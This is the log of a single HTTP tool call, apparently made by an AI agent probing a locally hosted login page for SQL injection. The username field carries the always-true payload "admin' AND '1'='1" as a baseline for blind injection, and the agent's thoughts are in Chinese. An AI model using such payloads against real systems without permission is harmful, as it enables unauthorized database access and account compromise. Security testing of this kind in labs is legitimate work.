# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 发送恒真条件Payload建立TRUE基线

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 对比响应JSON字段差异","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin' AND '1'='1\u0026password=aaaaaaaa\u0026submit=submit","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32797/index.php"},"human_readable_thought":"发送恒真条件Payload建立TRUE基线","identifier":"login_baseline_true_condition","next_movements":[{"id":"baseline_true_test","op":"doing"}]}
```

